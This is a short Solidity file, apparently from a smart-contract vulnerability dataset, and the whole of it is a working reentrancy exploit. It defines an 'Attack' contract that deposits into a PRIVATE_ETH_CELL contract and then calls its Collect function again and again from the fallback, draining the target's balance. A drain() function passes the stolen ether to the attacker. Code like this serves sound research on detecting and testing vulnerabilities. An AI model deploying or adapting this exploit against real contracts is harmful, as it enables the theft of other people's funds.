pragma solidity ^0.4.24;
import "../dataset/reentrancy/0x4e73b32ed6c35f570686b89848e5f39f20ecc106.sol";

contract Attack {
    PRIVATE_ETH_CELL public target;
    uint public amount;
    address public owner;

    constructor(address _t) public {
        target = PRIVATE_ETH_CELL(_t);
        owner = msg.sender;
    }

    function attack() public payable {
        amount = msg.value;
        target.Deposit.value(msg.value)();
        target.Collect(amount);
    }

    function() public payable {
        if (address(target).balance >= amount) {
            target.Collect(amount);
        }
    }

    function drain() public {
        owner.transfer(address(this).balance);
    }
}
